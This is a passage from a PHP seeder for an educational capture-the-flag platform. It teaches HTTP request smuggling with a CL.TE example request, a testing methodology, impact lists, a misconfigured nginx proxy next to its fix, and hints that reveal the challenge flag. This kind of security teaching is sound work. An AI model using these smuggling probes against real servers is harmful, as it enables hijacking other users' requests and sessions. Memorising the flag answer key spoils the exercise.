            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html',
            'cwe_url'      => 'https://cwe.mitre.org/data/definitions/444.html',
            'portswigger_url' => 'https://portswigger.net/web-security/request-smuggling',

            'learn_content' => '## What is HTTP Request Smuggling?

**HTTP Request Smuggling** exploits discrepancies in how front-end and back-end servers parse HTTP request boundaries. It arises when two servers disagree on which header — `Content-Length` (CL) or `Transfer-Encoding: chunked` (TE) — determines where one request ends and the next begins.

### Attack Types
| Type | Front-end uses | Back-end uses |
|------|---------------|--------------|
| CL.TE | Content-Length | Transfer-Encoding |
| TE.CL | Transfer-Encoding | Content-Length |
| TE.TE | Transfer-Encoding | Transfer-Encoding (obfuscated) |

### CL.TE Example
```
POST / HTTP/1.1
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```
Front-end sees 13 bytes. Back-end processes chunked body, ends at `0`, leaves `SMUGGLED` in the buffer — prepended to the next legitimate request.',

            'why_test_content' => '## Why Test for Request Smuggling

Request smuggling is difficult to detect with standard scanning tools and has severe impact:
- Bypass front-end security controls and WAFs
- Steal other users\' credentials and session tokens
- Poison the front-end cache to serve attacker-controlled responses
- Trigger reflected XSS that bypasses CSP

PortSwigger\'s research found smuggling vulnerabilities in major cloud platforms, CDNs, and enterprise load balancers.',

            'scenario' => '## Scenario

This is an **educational** challenge. The HelpDesk portal is behind a reverse proxy that handles HTTP/1.1 request routing. The HTTP transcript on this page contains a CL.TE example showing how smuggling works.

Your goal: read the page source carefully. The flag is hidden in an HTML comment within the HTTP transcript section.',

            'vapt_methodology' => '## Request Smuggling Testing Methodology

1. **Identify proxy architecture**: look for `Via`, `X-Forwarded-For`, `CF-Ray` headers — these indicate a front-end proxy
2. **Use Burp\'s HTTP Request Smuggler extension**: sends automated CL.TE and TE.CL probes
3. **Manual CL.TE probe**: send a request with both `Content-Length` and `Transfer-Encoding: chunked` headers where they disagree
4. **Time-based detection**: a 10-second response delay suggests the back-end is waiting for more chunked data
5. **Confirm with differential response**: a different response for the next request confirms smuggling
6. **PortSwigger Labs**: practice in a controlled environment before testing production',

            'evidence_guidance' => '## Evidence for Request Smuggling

1. Burp request showing the CL.TE or TE.CL probe
2. Timing comparison showing the back-end delay
3. Differential response showing the smuggled prefix affected a subsequent request
4. Flag found in the page HTML source comment on this challenge',
        ]);

        $this->addHints($ch, [
            1 => 'This is a source-reading challenge. Navigate to `/challenges/smuggling` and view the page source with Ctrl+U (or Cmd+U on Mac). Read the HTML carefully — the flag is hidden in a comment.',
            2 => 'The flag is in an HTML comment near the HTTP transcript section on the page. HTML comments look like `<!-- ... -->`. Search the source for `flag` or `CW-`.',
            3 => 'View page source of `/challenges/smuggling`. Find the line `<!-- flag: CW-SMUGGLING-CLTE-FOUND -->` in the HTTP transcript section. That is your flag: `CW-SMUGGLING-CLTE-FOUND`.',
        ]);

        $this->addExplanation($ch,
            'HTTP Request Smuggling exploits discrepancies between front-end and back-end HTTP parsers\' interpretation of Content-Length vs Transfer-Encoding headers, allowing injection of requests that "poison" subsequent legitimate requests.',
            'In a CL.TE attack: the front-end proxy trusts `Content-Length` and forwards the full body to the back-end. The back-end processes `Transfer-Encoding: chunked`, sees the final `0` chunk, and treats remaining bytes as the start of the next request. These "smuggled" bytes are prepended to whatever the next user sends, potentially stealing their credentials, headers, or session tokens.',
            'Attacker can bypass WAF/authentication, capture other users\' request headers (including cookies and auth tokens), poison the request queue to cause 403/500 errors for other users, and trigger server-side cache poisoning that serves malicious responses to all users.',
            'Use Burp Suite\'s HTTP Request Smuggler extension for automated detection. Manual: send ambiguous CL+TE requests and observe timing. Check for differential responses in subsequent requests. Review proxy and load balancer configuration for HTTP/1.1 keep-alive handling.'
        );

        $this->addRemediation($ch,
            '# Misconfigured nginx reverse proxy (accepts both CL and TE)
proxy_pass http://backend;
# Missing: proxy_http_version 1.1; or TE normalisation',
            '# Secure nginx configuration
proxy_http_version 1.1;
proxy_set_header Connection "";
# Forces HTTP/1.1 persistent connections without TE ambiguity

# Even better: use HTTP/2 end-to-end (eliminates CL/TE ambiguity entirely)
http2 on;',
            "1. **Use HTTP/2 end-to-end** where possible — HTTP/2 eliminates the CL vs TE ambiguity\n2. **Normalise ambiguous requests** at the front-end: if both CL and TE are present, reject or strip one\n3. **Disable HTTP/1.1 keep-alive** on the front-end→back-end leg if not required\n4. **Use PortSwigger\'s HTTP Request Smuggler** extension for regular scanning\n5. **Keep proxy software updated**: smuggling exploits have been patched in recent versions of HAProxy, nginx, and Apache Traffic Server"
        );
    }

    // =========================================================================
    // Helper methods
    // =========================================================================
    private function addHints(Challenge $challenge, array $hints): void
    {
        foreach ($hints as $tier => $content) {
            ChallengeHint::updateOrCreate(
                ['challenge_id' => $challenge->id, 'tier' => $tier],
                ['content' => $content]
            );
        }
    }

    private function addExplanation(Challenge $challenge, string $rootCause, string $technical, string $impact, string $detection): void
    {
        ChallengeExplanation::updateOrCreate(
            ['challenge_id' => $challenge->id],
            [
                'root_cause' => $rootCause,
                'technical_detail' => $technical,
                'impact' => $impact,
                'detection_methodology' => $detection,
            ]
        );
    }

    private function addRemediation(Challenge $challenge, string $vulnCode, string $secureCode, string $practices): void
    {
        ChallengeRemediation::updateOrCreate(
            ['challenge_id' => $challenge->id],
            [
                'vulnerable_code' => $vulnCode,
                'secure_code' => $secureCode,
                'secure_practices' => $practices,
            ]
        );
    }
}
